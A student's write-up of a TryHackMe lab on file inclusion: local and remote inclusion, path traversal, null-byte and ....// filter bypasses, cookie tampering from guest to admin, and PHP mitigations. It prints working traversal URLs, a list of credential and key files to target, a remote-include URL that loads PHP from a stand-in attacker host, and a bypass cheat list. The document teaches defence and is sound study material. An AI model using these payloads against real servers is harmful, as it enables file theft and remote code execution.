# File Inclusion Vulnerability Research Report

**Project:** Exploring File Inclusion Vulnerabilities in Web Applications  
**Platform:** TryHackMe Lab Environment

---

## Executive Summary

This report documents my hands-on exploration of file inclusion vulnerabilities, one of the most critical web application security issues. Through practical exercises in a controlled lab environment, I investigated Local File Inclusion (LFI), Remote File Inclusion (RFI), and path traversal techniques. The project provided invaluable insights into how improper input validation can expose sensitive system files and even enable remote code execution.

---

## Introduction: What is File Inclusion?

File inclusion vulnerabilities represent a class of security flaws where web applications improperly handle user-supplied input to access files on the server. These vulnerabilities typically occur when applications rely on parameters (query strings attached to URLs) to retrieve and display files without adequate validation or sanitization.

Consider a typical scenario: a web application allows users to access their CVs through a URL parameter like `http://webapp.thm/get.php?file=userCV.pdf`. The `file` parameter controls which file is displayed, but what happens when an attacker manipulates this input?

### Why Do File Inclusion Vulnerabilities Happen?

These vulnerabilities are commonly found in poorly written web applications, particularly those using PHP, though they can affect any language that handles file operations. The root cause is almost always **inadequate input validation**. When user inputs aren't properly sanitized or filtered, attackers can pass malicious input to file inclusion functions, causing the application to access unintended files.

### The Risk Profile

The consequences of file inclusion vulnerabilities are severe:

- **Data leakage**: Attackers can read sensitive files including source code, configuration files, credentials, and system files
- **Information disclosure**: Operating system details, application structure, and environment variables become exposed
- **Remote Code Execution (RCE)**: When combined with file upload capabilities, LFI can lead to complete server compromise
- **Denial of Service**: Malicious payloads can exhaust server resources

---

## Path Traversal: The Foundation

Path traversal, also known as directory traversal, is a fundamental technique used in file inclusion attacks. This vulnerability allows attackers to read resources outside the application's root directory by manipulating directory paths.

### How Path Traversal Works

The attack exploits the relative path navigation concept using `../` (double-dot-slash), which moves up one directory level in both Linux and Windows systems. Let's examine the concept:

**Normal Operation:**

- Application root: `/var/www/app/`
- User requests: `userCV.pdf`
- Expected location: `/var/www/app/CVs/userCV.pdf`

**Path Traversal Attack:**

- Attacker requests: `../../../../etc/passwd`
- Navigates: Up 4 levels → Root `/` → Into `/etc/` → Reads `passwd`
- Result: Reads the Linux password file

### Understanding the Exploit

Each `../` moves one directory level up the hierarchy. Starting from `/var/www/app/CVs/`:

1. `../` → `/var/www/app/`
2. `../../` → `/var/www/`
3. `../../../` → `/var/`
4. `../../../../` → Root `/`
5. `../../../../etc/` → `/etc/`
6. `../../../../etc/passwd` → Complete file path

This technique works on both Linux and Windows systems, though Windows paths differ slightly:

- Windows: `../../../../boot.ini` or `../../../../windows/win.ini`

### Common Target Files

During testing, several OS files provide valuable information:

| Location                      | Description                       |
| ----------------------------- | --------------------------------- |
| `/etc/issue`                  | System identification message     |
| `/etc/profile`                | System-wide environment variables |
| `/proc/version`               | Linux kernel version              |
| `/etc/passwd`                 | Registered system users           |
| `/etc/shadow`                 | User password hashes              |
| `/root/.bash_history`         | Command history for root user     |
| `/var/log/apache2/access.log` | Web server access logs            |
| `/var/mail/root`              | Email for root user               |
| `/root/.ssh/id_rsa`           | SSH private keys                  |
| `C:\boot.ini`                 | Windows boot configuration        |

---

## Local File Inclusion (LFI) - Deep Dive

LFI occurs when web applications include local files based on user-supplied input. PHP functions like `include`, `require`, `include_once`, and `require_once` are common culprits. Let me walk through the progressive scenarios I encountered during testing.

### Basic LFI

**Scenario:** A simple web application includes files based on a language parameter.

```php
<?PHP
    include($_GET["lang"]);
?>
```

**Analysis:** This is the most basic case—no directory specified, no validation.

**Exploit:**

```
http://webapp.thm/index.php?lang=/etc/passwd
```

Direct access to sensitive files without any filtering. The application immediately exposes system files.

![Basic LFI](../screenshots/basic-LFI.png)

### Directory Specified

**Scenario:** Developer attempted to restrict file inclusion to a specific directory.

![Directory Restriction](../screenshots/directory-restriction.png)

**Analysis:** The application prepends `THM-profile/` but performs no additional validation.

**Exploit:**

By traversing up the directory tree, I bypassed the intended restriction.

![Bypassed Directory Restriction](../screenshots/bypassed-directory-restriction.png)

### Black Box Testing with Error Messages

**Scenario:** The entry point is `index.php?lang=EN`, and I encountered an error after submitting invalid input.

**Error Received:**

```
Warning: include(languages/THM.php): failed to open stream: No such file or directory
in /var/www/html/THM-4/index.php on line 12
```

**Analysis:** Critical information disclosed:

1. The application appends `.php` to inputs
2. Files are included from the `languages/` directory
3. Full path: `/var/www/html/THM-4/`
4. Using `THM` shows the function structure: `include(languages/THM.php);`

**Initial Exploit Attempt:**

```
http://webapp.thm/index.php?lang=../../../../etc/passwd
```

**Error:** Still receives `.php` suffix, tries to access `passwd.php` which doesn't exist.

**Bypass Technique - Null Byte Injection:**

![Null Byte Injection](../screenshots/null-byte-injection.png)

The null byte (`%00`) terminates the string, preventing `.php` from being appended. This classic technique tricks the application into ignoring everything after the null byte.

**Note:** This technique is disabled in PHP 5.3.4 and above, making it environment-dependent.

### Filtering Sensitive Keywords

**Scenario:** The application attempts to block access to `/etc/passwd`.

**Analysis:** Two bypass methods available:

**Method 1 - Null Byte:**

```
http://webapp.thm/index.php?lang=/etc/passwd%00
```

**Method 2 - Dot Traversal:**

```
http://webapp.thm/index.php?lang=/etc/passwd/.
```

Why the dot works: `/etc/passwd/.` refers to the current directory (`.`) which is `/etc/passwd`. This similar to how `cd .` in Linux stays in the current directory while `cd ..` moves up one level.

### Filtering Path Traversal Sequences

**Scenario:** The application attempts to remove `../` sequences.

**Error Analysis:**

```
Warning: include(languages/etc/passwd): failed to open stream
```

The warning reveals that `../` is being stripped, leaving `etc/passwd` without proper traversal.

**Exploit - Double Encoding:**

```
http://webapp.thm/index.php?lang=....//....//....//....//....//etc/passwd
```

**Why it Works:**

1. First pass: Application strips first `../` → leaves `....//`
2. Second `..` remains → `../`
3. Pattern repeats, preserving traversal

The single-pass filter is insufficient—after the first replacement, the remaining double-dots form valid traversal sequences.

### Enforced Directory in Input

**Scenario:** The application requires the directory to be present in the input.

**Analysis:** Need to include required directory AND traverse out of it.

**Exploit:**

```
http://webapp.thm/index.php?lang=languages/../../../../../etc/passwd
```

By including `languages/` at the beginning, the application accepts the input, then I traverse up and access sensitive files.

---

## Remote File Inclusion (RFI)

RFI represents the most dangerous form of file inclusion vulnerabilities, as it can lead to Remote Code Execution (RCE) on the target server.

### Understanding RFI

While LFI allows reading local files, RFI enables including files from remote servers. The attack flow:

**Requirements:**

- `allow_url_fopen` must be enabled in PHP
- Improper input validation
- No whitelisting of allowed hosts/protocols

**Attack Scenario:**

1. **Attacker Setup:**

   ```php
   <?PHP echo "Hello THM"; ?>
   ```

   Hosted at: `http://attacker.thm/cmd.txt`

2. **Payload Injection:**

   ```
   http://webapp.thm/index.php?lang=http://attacker.thm/cmd.txt
   ```

3. **Server Behavior:**
   - Web application receives malicious URL
   - Sends GET request to attacker's server
   - Fetches and includes remote file
   - Executes PHP code on target server
   - Returns output to attacker

**Severity:** RFI is more critical than LFI because:

- **Remote Command Execution:** Can execute arbitrary code
- **Persistent Access:** Install web shells
- **Information Disclosure:** Expose server details
- **Cross-Site Scripting (XSS):** Inject malicious client-side code
- **Denial of Service:** Overwhelm server resources

### Hands-On RFI Exploitation

In the lab playground environment (`/playground.php`), I tested RFI by hosting a simple PHP file that returns system information.

![RFI Attack Flow](../screenshots/RFI-attack-01.png)

**Result:** Successfully executed the `hostname` command through the remote include, demonstrating the critical nature of this vulnerability.

![RFI Attack Flow](../screenshots/RFI-attack-02.png)

---

## Capture the Flag Challenges

To demonstrate practical exploitation, the lab included several CTF challenges:

### Flag #1: Basic Path Traversal

- **Location:** `/etc/flag1`
- **Technique:** Modified the method to POST and path traversal payload for `/etc/flag1`
- **Result:** Successfully captured flag

![Captured Flag](../screenshots/captured-flag.png)

### Flag #2: Cookie-Based Privilege Escalation

- **Location:** `/etc/flag2`
- **Technique:** Cookie manipulation for privilege escalation
- **Result:** Captured flag after bypassing access restrictions

**Detailed Exploitation:**

This lab demonstrated that authentication and authorization controls can be manipulated through cookie values. The application was checking user privileges based on cookie values rather than server-side session validation.

**Exploitation Steps:**

1. **Initial Assessment:** Attempted to access `/etc/flag2` through normal path traversal
2. **Access Denied:** Encountered restriction based on current user privileges
3. **Cookie Inspection:** Used browser developer tools to examine active cookies
4. **Cookie Manipulation:** Identified a cookie value set to `guest`
5. **Privilege Escalation:** Modified the cookie value from `guest` to `admin`
6. **Flag Retrieval:** Re-submitted the request with elevated privileges and captured the flag

![Manipulated Cookies](../screenshots/cookie-manipulation.png)
![Successful in gaining unauthorized access](../screenshots/successful-unauthorized-access.png)

### Flag #3: Advanced Filter Bypass with Request Method Manipulation

- **Location:** `/etc/flag3`
- **Technique:** Method switching and Burp Suite interception
- **Result:** Successful flag retrieval

**Detailed Exploitation:**

This lab introduced an interesting twist—the application used `$_REQUEST` instead of `$_GET`, which accepts input from multiple HTTP methods (GET, POST, COOKIE). Despite GET still working, I demonstrated the versatility by switching to POST method.

**Tools Used:**

- Burp Suite (Interceptor and Repeater)
- Foxy Proxy for browser traffic routing

**Exploitation Steps:**

1. **Initial Discovery:** Started with GET requests to identify the vulnerable parameter
2. **Burp Interception:** Configured Foxy Proxy to route traffic through Burp Suite
3. **Request Capture:** Intercepted the vulnerable GET request in Burp Suite Proxy
4. **Method Switch:** Changed from GET to POST in Burp Suite Repeater
5. **Parameter Injection:** Modified the `file` parameter to include the path traversal payload for `/etc/flag3`
6. **Execution:** Sent the modified POST request and retrieved the flag

**Technical Insight:**

This demonstrates that when applications use `$_REQUEST`, attackers have multiple vectors. Even if GET parameters seem filtered or blocked, POST parameters might bypass those restrictions. This is why input validation should explicitly reference the intended superglobal array (`$_GET`, `$_POST`, `$_COOKIE`) rather than the catch-all `$_REQUEST`.

![burp interception](../screenshots/burp-interception.png)
![method switch](../screenshots/method-switch.png)
![parameter injection](../screenshots/parameter-injection.png)

---

## Testing Methodology

Based on this exploration, here's a systematic approach for testing file inclusion vulnerabilities:

### 1. Entry Point Discovery

- Identify input vectors: GET, POST, COOKIE, HTTP headers
- Look for file-related parameters (file, page, include, view, etc.)
- **Cookie Manipulation**: Inspect and modify cookie values, especially authentication/role-based cookies (e.g., changing `guest` to `admin`)
- **Important**: Test applications using `$_REQUEST` with multiple HTTP methods—even if GET parameters are filtered, POST might bypass restrictions

### 2. Valid Input Testing

- Submit expected values to understand normal behavior
- Observe response format and directory structure

### 3. Invalid Input Testing

- Test special characters and common file names
- Submit absolute paths and relative paths
- Try null bytes and encoding variations

### 4. Error Message Analysis

- Errors often reveal:
  - Application path structure
  - Included extensions
  - Applied filters
  - Directory configurations

### 5. Tool Usage

- Browser developer tools for basic testing
- **Burp Suite** for advanced manipulation:
  - Intercept and modify requests in real-time
  - Switch HTTP methods (GET ↔ POST) using Repeater
  - Decode/encode payloads
  - Test various encodings
  - Observe detailed responses
- **Foxy Proxy** or similar proxy extension for routing traffic through Burp
- Don't always trust what you supply in input forms—use address bar or Burp Suite to verify actual requests sent

### 6. Filter Understanding

- Identify what input validation exists
- Determine whether filters are single-pass or recursive
- Test combinations of bypass techniques

### 7. Proof of Concept

- Attempt to read known files: `/etc/passwd`, `boot.ini`
- Verify read permissions
- Document successful paths

---

## Mitigation Strategies

Preventing file inclusion vulnerabilities requires a defense-in-depth approach:

### 1. Keep Systems Updated

- Regularly update web application frameworks
- Patch known vulnerabilities promptly
- Stay informed about security advisories

### 2. Disable Dangerous PHP Features

```php
allow_url_fopen = Off
allow_url_include = Off
```

These settings prevent RFI attacks entirely.

### 3. Turn Off Error Messages in Production

- Disable debug mode
- Suppress detailed error output
- Log errors securely without exposing paths

### 4. Implement Proper Input Validation

```php
// Whitelisting approach (RECOMMENDED)
$allowed = array("EN.php", "AR.php", "FR.php");
if (in_array($_GET['lang'], $allowed)) {
    include("languages/" . $_GET['lang']);
} else {
    include("languages/default.php");
}

// Path validation
$path = realpath("languages/" . $file);
$base = realpath("languages/");
if (strpos($path, $base) === 0) {
    include($path);
}

// NEVER use $_REQUEST - use specific superglobal arrays
// $_REQUEST accepts input from GET, POST, and COOKIE
// This creates multiple attack vectors and makes input validation difficult
```

### 5. Web Application Firewall (WAF)

- Deploy WAF to filter malicious requests
- Configure rules for common attack patterns
- Update signatures regularly

### 6. Principle of Least Privilege

- Run web server with minimal necessary permissions
- Restrict file system access to specific directories
- Use chroot or similar containerization

### 7. Security Code Review

- Never trust user input
- Validate all inputs
- Use whitelisting over blacklisting
- Avoid dynamic includes when possible

---

## Key Learnings and Insights

This hands-on exploration provided several critical insights:

### Technical Learnings

1. **Error messages are goldmines** for attackers—they reveal application structure, paths, and filtering mechanisms
2. **Single-pass filters are insufficient**—always implement recursive validation
3. **Null byte injection** shows how encoding issues create security holes
4. **Black-box testing relies heavily on** observable behavior and error analysis
5. **RFI requires specific conditions** but is exponentially more dangerous than LFI
6. **`$_REQUEST` creates multiple attack vectors**—applications using `$_REQUEST` can be exploited via GET, POST, or COOKIE parameters, providing multiple bypass opportunities

### Security Awareness

1. **Input validation is non-negotiable**—every user input must be validated and sanitized
2. **Defense in depth matters**—no single security measure is sufficient
3. **Principle of least privilege** minimizes damage when vulnerabilities exist
4. **Transparency in error handling** should be balanced with security needs

### Attack Thinking

1. **Systematic enumeration** is more effective than random attempts
2. **Understand how filters work** before attempting bypasses
3. **Multiple techniques** may be needed—persistence matters
4. **Documentation of successful exploits** helps prevent similar issues

---

## Conclusion

This exploration into file inclusion vulnerabilities revealed both their sophistication and their critical nature in web application security. What started as simple path traversal escalated to null byte injection, filter bypass, and eventually remote code execution. The progression through various filter scenarios demonstrated that attackers don't give up—they adapt.

For developers, this research emphasizes the absolute necessity of proper input validation, security configurations, and defense-in-depth strategies. For security professionals, it highlights the importance of systematic testing, error analysis, and understanding attack techniques.

Most importantly, this project reinforced that security is not a binary state but a continuous process of identification, mitigation, and improvement. The most dangerous vulnerability is the one you don't know exists.

As web applications continue to grow in complexity and attack surface, understanding and preventing file inclusion vulnerabilities remains a critical skill in the cybersecurity toolkit.

---

## References

- TryHackMe File Inclusion Room
- OWASP - Path Traversal

---

### Common Bypass Techniques

```
../../
....//
%00
%2e%2e%2f
..%2F
%00.php
/./
/../
```

---
